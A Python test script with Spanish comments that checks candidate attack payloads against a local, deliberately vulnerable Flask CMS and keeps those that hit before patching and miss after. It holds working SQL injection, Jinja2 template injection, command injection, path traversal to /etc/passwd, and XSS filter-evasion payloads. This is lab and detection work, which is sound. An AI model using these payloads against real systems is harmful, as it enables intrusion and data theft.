# -*- coding: utf-8 -*-
"""Banco de pruebas para payloads CANDIDATOS.

Un payload nuevo solo entra al catalogo si cumple las DOS condiciones:

  1. acierta contra el objetivo VULNERABLE  (si no, no aporta deteccion)
  2. NO acierta contra el objetivo PARCHEADO (si acierta, es un falso
     positivo y tira por tierra la afirmacion central del proyecto)

No se reimplementa ningun criterio de exito: se sustituye la lista de
payloads del vector y se deja que el motor de siempre decida. Duplicar
el criterio aqui seria el error que este proyecto ya pago tres veces.

Uso:
    python probar_payloads.py            contra el CMS en :5000
"""
from __future__ import annotations

import sys
import time
from typing import Any, Dict, List

from attacks.cms_attacker import CMSAttacker
from lab import snapshots
from lab.catalog import VULNERABILITIES, patch_for, target_kind_from_file

URL = "http://127.0.0.1:5000"
TARGET = "cms"
TFILE = "cms/app.py"

# --------------------------------------------------------------------------
# Candidatos. Cada familia va con la fuente de la que se tomo la TECNICA,
# no el texto literal: los valores estan adaptados a este objetivo
# (SQLite, Flask/Jinja2, Werkzeug) porque un payload de MySQL aqui no
# prueba nada.
# --------------------------------------------------------------------------
CANDIDATOS: Dict[str, List[Any]] = {
    # PayloadsAllTheThings / SQL Injection: evasion por comentario
    # interno, por mayusculas alternadas y por salto de linea. El motor
    # es SQLite, asi que nada de MySQL ni de consultas apiladas.
    "sql": [
        ("admin'/**/oR/**/'1'='1", "x"),
        ("admin'%0aOR%0a'1'='1", "x"),
        ("AdMiN'--", "x"),
        ("' oR 1=1--", "x"),
        ("admin' OR 2>1--", "x"),
        ("' OR 'x'='x'/*", "x"),
        ("admin'\tOR\t'1'='1", "x"),
        ("' UNION SELECT name,2,3,4,5,6,7,8,9 FROM sqlite_master--", "x"),
    ],
    # PayloadsAllTheThings / Server Side Template Injection - Jinja2.
    # Lo que importa es que el resultado NO viaje en el payload: si la
    # respuesta trae el numero calculado, lo calculo el motor.
    "ssti": [
        ("{% print(7*13) %}", "91"),
        ("{{ 11*11 }}", "121"),
        ("{{ [1,2,3]|length * 17 }}", "51"),
        ("{{ lipsum.__globals__['os'].name }}", "nt"),
        ("{{ url_for.__globals__ }}", "__builtins__"),
        ("{{ get_flashed_messages.__globals__ }}", "__builtins__"),
        ("{{ ''.__class__.__mro__ }}", "object"),
        ("{{ namespace.__init__.__globals__ }}", "builtins"),
    ],
    # PayloadsAllTheThings / Command Injection: separadores de campo
    # alternativos y expansion de llaves, que es lo que salta un filtro
    # que solo busca espacios.
    "cmd": [
        "127.0.0.1;{echo,CMDINJECTED_TOKEN}",
        "127.0.0.1%0d%0aecho CMDINJECTED_TOKEN",
        "127.0.0.1;echo$IFS$9CMDINJECTED_TOKEN",
        "127.0.0.1\t;\techo CMDINJECTED_TOKEN",
        "127.0.0.1 && ec''ho CMDINJECTED_TOKEN",
        "127.0.0.1 ; e\\cho CMDINJECTED_TOKEN",
        "127.0.0.1$(echo CMDINJECTED_TOKEN)",
        "127.0.0.1 | printf CMDINJECTED_TOKEN",
    ],
    # PayloadsAllTheThings / Directory Traversal: variantes de
    # codificacion que no estaban, y la forma absoluta de Windows.
    "path": [
        "..%255c..%255c..%255cwindows%255cwin.ini",
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "..%u2215..%u2215..%u2215etc/passwd",
        "....\\/....\\/....\\/etc/passwd",
        "..%00/../../etc/passwd",
        "/../../../../../../etc/passwd",
        "..//..//..//etc/passwd",
        "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    ],
    # OWASP XSS Filter Evasion Cheat Sheet: etiquetas que no son script
    # y manejadores que disparan sin interaccion del usuario.
    "xss_reflected": [
        "<details open ontoggle=alert(1)>",
        "<ScRiPt>alert('XSS-reflected')</ScRiPt>",
        "<body onload=alert(1)>",
        "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\">",
        "<input autofocus onfocus=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    ],
}


def _vuln(key):
    return next(v for v in VULNERABILITIES if v.key == key)


def _atacar(key: str, payloads: List[Any]) -> bool:
    """Corre SOLO ese vector con SOLO esos payloads. Devuelve si acerto."""
    v = _vuln(key)
    original = v.payloads
    # `Vulnerability` es un dataclass CONGELADO: el catalogo es la fuente
    # unica y no se deja mutar por accidente, que es justo lo correcto.
    # Aqui se fuerza a proposito y se repone en el `finally`.
    object.__setattr__(v, "payloads", payloads)
    try:
        a = CMSAttacker(URL, target_file=TFILE, fast=True)
        r = a.run_attack_by_name(key)
        return bool(r is not None and r.success)
    finally:
        object.__setattr__(v, "payloads", original)


def _parchear_todo() -> int:
    ruta = snapshots.resolve_target_path(TARGET)
    kind = target_kind_from_file(str(ruta))
    texto = ruta.read_text("utf-8")
    n = 0
    for v in VULNERABILITIES:
        try:
            patron, fix = patch_for(v.key, kind)
        except Exception:
            continue
        if patron and fix and patron in texto:
            texto = texto.replace(patron, fix, 1)
            n += 1
    tmp = ruta.with_suffix(".py.tmp")
    tmp.write_text(texto, "utf-8")
    import os
    os.replace(tmp, ruta)          # atomico: el reloader puede leer a medias
    return n


def main() -> int:
    print(f"  objetivo {URL}\n")
    vulnerable: Dict[str, List[Any]] = {}

    print("  FASE A — contra el objetivo VULNERABLE (debe acertar)")
    for key, cands in CANDIDATOS.items():
        buenos = []
        for p in cands:
            ok = _atacar(key, [p])
            etiqueta = p[0] if isinstance(p, tuple) else p
            print(f"    {'HIT ' if ok else 'miss'}  {key:14s} {etiqueta!r:62.62}")
            if ok:
                buenos.append(p)
        vulnerable[key] = buenos
        print(f"    -> {len(buenos)}/{len(cands)} aciertan\n")

    print("  aplicando los 12 parches...")
    n = _parchear_todo()
    print(f"  {n} parches aplicados; esperando el reload de Flask")
    time.sleep(4)

    if _atacar("sql", [("admin'--", "x")]):
        print("  ABORTA: tras parchear, el payload de control SIGUE "
              "acertando. Los parches no se aplicaron, asi que la fase B "
              "no probaria nada.")
        return 3
    print("  control negativo: el payload de siempre ya no acierta.")

    print("\n  FASE B — contra el objetivo PARCHEADO (NO debe acertar)")
    finales: Dict[str, List[Any]] = {}
    for key, buenos in vulnerable.items():
        limpios = []
        for p in buenos:
            ok = _atacar(key, [p])
            etiqueta = p[0] if isinstance(p, tuple) else p
            if ok:
                print(f"    FALSO POSITIVO  {key:14s} {etiqueta!r:52.52}")
            else:
                limpios.append(p)
        finales[key] = limpios
        print(f"    {key:14s} {len(limpios)}/{len(buenos)} sin falso positivo")

    print("\n" + "=" * 68)
    print("  PAYLOADS QUE ENTRAN (aciertan vulnerable, callan parcheado)")
    total = 0
    for key, ps in finales.items():
        total += len(ps)
        print(f"\n  {key}  ({len(ps)})")
        for p in ps:
            print(f"      {p!r}")
    print(f"\n  TOTAL: {total} de "
          f"{sum(len(c) for c in CANDIDATOS.values())} candidatos")
    return 0


if __name__ == "__main__":
    sys.exit(main())
